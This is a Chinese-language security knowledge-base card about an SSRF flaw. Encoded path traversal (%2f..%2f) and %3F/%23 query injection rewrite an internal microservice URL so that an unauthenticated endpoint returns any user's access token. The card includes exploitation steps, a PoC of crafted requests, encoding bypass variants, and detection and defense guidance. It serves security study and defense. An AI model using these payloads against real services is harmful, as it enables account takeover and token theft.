---
id: web-generic-ssrf-microservice-path-variable-traversal-query-injection-token-leak
title: 微服务内部调用 URL 的路径变量注入：%2f../ 穿越 + %3F/%23 改写内部查询参数，无鉴权内部接口回显任意用户访问令牌
type: scenario
domain: web
path: web/generic/ssrf
technique: internal-microservice-path-variable-traversal-query-injection-access-token-leak
tags:
- web
- ssrf
- path-traversal
- query-injection
- internal-api
- microservice
- idor
- access-token
- account-takeover
cve: []
severity: critical
confidence: high
status: verified
created: '2026-12-16'
updated: '2026-12-16'
verification:
  verified_by: V1336
  verified_at: '2026-12-16T23:28:52+08:00'
  notes: 已对照原文全文核对：外层接口将路径变量拼入内部 GET URL 并在响应中泄漏 request.uri.href 与 token、%2f..%2f 回退根路径、%3F 开新查询串、%23 注释尾部、内部服务无鉴权按 user_id 返回任意用户访问令牌均与原文一致；卡片用 example.com 占位无原站URL/作者；无组件版本信息；dedup 复核 top 候选为自身、其余非同链。
url: /docs/web/generic/ssrf/web-generic-ssrf-microservice-path-variable-traversal-query-injection-token-leak/
draft: false
kb_aliases:
- 路径变量拼进内部API URL
- '%3F 与 %23 截断拼接查询参数'
- 内部微服务无鉴权返回访问令牌
- 微服务 IDOR 账号接管
- partner uuid 路径穿越读 token
- 编码斜杠穿越内部 REST 路径
---

## 一句话结论

前端接口把用户可控的路径段（如 statement uuid）拼进发往后端微服务的内部 GET URL 时，用 URL 编码的 `%2f..%2f` 穿越到任意内部路径，再用 `%3F` 开启新的查询串、`%23` 注释掉框架追加的 `user_id=自己` 尾部，就能以 `user_id=受害者` 调用无鉴权内部接口，从响应中拿到任意用户的访问令牌完成账号接管。

## 原理

- 外层接口（如 `/p3/money/statements/view/<id>`）把一个路径变量原样拼进对内部微服务的请求：`http://127.0.0.1:123/v1/statements/<id>?earnings_structure_type=&locale=en&statement_uuid=<id>&user_id=<自己>`。URL 的 host 固定、凭据随请求带出，但路径段与后续拼接用 `?`、`&` 字符串拼接完成。
- 内部微服务之间默认“内网即可信”，不做鉴权，身份完全取自查询参数里的 `user_id`：谁把 `user_id` 写成谁，就返回谁的数据。此外响应里的调试字段 `request.uri.href` 会把完整内部请求 URL 原样透出，等于给攻击者一个回显内部 URL 结构的读眼。
- 路径段里的 `/` 在拼接进 URL 前被 URL 编码：`%2f..%2f..%2f..%2Fv1%2F...` 经过 HTTP 客户端的 URL 解析与路径规范化后，等价于从 `/v1/statements/` 向上回退到根目录再走到 `/v1/partners/<victim_uuid>/statements/current`。
- 框架在路径变量后追加的查询串是攻击者不需要的：用 `%3F` 可以在遍历后的路径后开一个新的查询串，用 `%23`（#）把后面框架拼上的 `&statement_uuid=...&user_id=your_user_id` 整段变成片段/注释，避免自己的 `user_id` 覆盖掉新加的 `user_id=VICTIM_UUID`。
- 攻击者拼接后的实际内部请求：`http://127.0.0.1:123/v1/statements/<任意id>/../../../v1/partners/<VICTIM_UUID>/statements/current?earnings_structure_type=&locale=en&user_id=<VICTIM_UUID>#...`；该内部 GET 不带 x-auth-header/Authorization 也能返回 `"token":"ACCESS_TOKEN_OF_USER"`，即受害者访问令牌。
- 之所以成立：同一串输入在两侧含义不同——外层只是把它当路径变量，内层 URL 解析器把 `%2f` 还原成 `/` 做路径规范化、把 `%3F` 还原成查询分隔符、把 `%23` 还原成片段分隔符；而内部服务对“内网来源”完全信任查询参数中的身份。

## 触发条件

- 存在一个用户可控的路径段/路由参数被外层服务直接拼进对内部服务的 URL（路径部分或查询部分）。
- 拼接前没有对 `/`、`?`、`#` 及其编码形式（`%2f`、`%3f`、`%23`，以及双重编码）做拒绝或规范化后的白名单校验；客户端允许在路径段里放百分号编码。
- 内部微服务对该端点不做鉴权，且身份由 `user_id` 等查询参数决定（IDOR）；返回体包含访问令牌或可用于接管的数据。
- 外层响应会把内部响应（至少部分字段）返回给用户；若内部响应不直接回显，也可用时间/状态差异盲测。
- 目标受害者 UUID/ID 可枚举或可从业务接口取得。

## 利用步骤

1. 找到一个接口（例如 `/p3/money/statements/view/current`），观察响应 JSON 中是否泄漏内部请求信息（`request.uri.href`/`pathname`/`query` 等），确认内部 URL 模板与拼接的参数（`statement_uuid`、`user_id`、固定 query 字段）。
2. 探测路径段转义：把 id 替换为 `xxx%2f..%2fxxx` 回看响应是否变化，确认 `%2f` 被还原成 `/` 且发生路径回退（原文用 `.../view/<a>%2f..%2f<b>` 确认路径归一化）。
3. 一路 `..` 回退到根，再拼出目标内部路径 `/v1/partners/<victim_uuid>/statements/current`。
4. 用 `%3F` 开启新的查询串，附加 `earnings_structure_type=&locale=en&user_id=<victim_uuid>`；用 `%23` 收尾截掉框架自动追加的 `&statement_uuid=...&user_id=自己的id`。
5. 发送请求：`https://partners.example.com/p3/money/statements/view/<任意uuid>%2f..%2f..%2f..%2Fv1%2Fpartners%2F<victim_uuid>%2Fstatements%2Fcurrent%3Fearnings_structure_type%3D%26locale%3Den%26user_id%3D<victim_uuid>%23`。
6. 从响应中读取 `token`（受害者访问令牌），替换自己的会话 Cookie/Authorization 即接管该用户账号；替换 `victim_uuid` 可批量接管任意用户。

## PoC

```text
# 外层接口（回显内部请求 URL 与 token）
GET https://partners.example.com/p3/money/statements/view/current
-> {"request":{"uri":{"href":"http://127.0.0.1:123/v1/partners/<id>/statements/current?earnings_structure_type=&locale=en&user_id=<id>"}},
    "token":"ACCESS_TOKEN_OF_USER", ...}

# 确认路径变量被拼进内部 URL 的路径段（%2f 被还原）
GET https://partners.example.com/p3/money/statements/view/4cb88fb1-d3fa-3a10-e3b5-ceef8ca71faa%2f..%2f4cb88fb1-d3fa-3a10-e3b5-ceef8ca71faa

# 穿越到根 + 改写成 partner 端点 + %3F 开新查询 + %23 注释旧参数
GET https://partners.example.com/p3/money/statements/view/15327ef1-2acc-e468-e17a-576a7d12312%2f..%2f..%2f..%2Fv1%2Fpartners%2FVICTIM_UUID%2Fstatements%2Fcurrent%3Fearnings_structure_type%3D%26locale%3Den%26user_id%3DVICTIM_UUID%23

# 等价的实际内部请求
http://127.0.0.1:123/v1/statements/15327ef1-2acc-e468-e17a-576a7d12312/../../../v1/partners/VICTIM_UUID/statements/current?earnings_structure_type=&locale=en&user_id=VICTIM_UUID#statement_uuid=...&user_id=attacker
```

说明：`%23` 之后的原始拼接参数被当作 URL fragment 丢弃，不会到达内部服务；若外层对 fragment 有处理，可用 `%26` 继续追加字段或用 `%00`/编码变体按目标环境实测。

## 变体与关联

- 变体：外层框架不允许编码斜杠时，尝试 `..%2f`、`%2e%2e%2f`、双重编码 `%252f`、反斜杠 `%5c`，以及覆盖代理/网关对路径做一次反向代理解码的场景。
- 变体：不穿越路径、只做查询参数注入时，若路径段里直接塞 `%3F`/`%26` 就能改写 `user_id` 等身份参数，可跳过 `..` 直接切换用户。
- 变体：若响应不回显内部内容，可用状态码/响应长度差异逐位盲测令牌或用户是否存在。
- 关联：[[web-generic-ssrf-hassio-addon-stdin-path-traversal-supervisor]]（路径变量/参数穿越改写内部 API 路径并借内部令牌调任意端点）。
- 关联：[[web-generic-ssrf-internal-static-server-query-truncation-traversal]]（内部 URL 拼接 + `?`/`#` 截断固定后缀 + `../` 穿越读文件）。
- 关联：[[web-generic-ssrf-node-url-template-port-userinfo-crlf-bypass]]（URL 模板拼接时的解析差异逃逸）。
- 边界：内部接口若校验来源令牌/双向认证、忽略查询参数中的 `user_id` 而只从认证主体取身份，或外层对路径段做严格白名单（UUID 正则）时本场景失效。

## 检测与防御

- 修复：不要把用户输入拼进内部 URL 的路径或查询串；路径参数用白名单正则（如严格 UUID 格式）校验并拒绝 `%`、`/`、`?`、`#`；使用 HTTP 客户端提供的 URI 构建器做路径段编码而不是字符串拼接。
- 加固：内部微服务不能“内网即可信”，所有端点都应鉴权，身份只能来自认证令牌/服务间证书，不能信任查询参数中的 `user_id`；对外部响应剥离 `request.uri` 等内部调试字段。
- 检测：访问日志中出现 `%2f..%2f`、`%3f`、`%23`、`%252f` 等编码穿越组合；对内部微服务的路径回退与跨服务路径（如 `/v1/partners/` 出现在 statement 路径下）；同一账号短时间内请求多个不同 victim UUID。
- 加固：网关与内部服务统一做路径规范化后再鉴权；对编码斜杠在路由层直接拒绝。
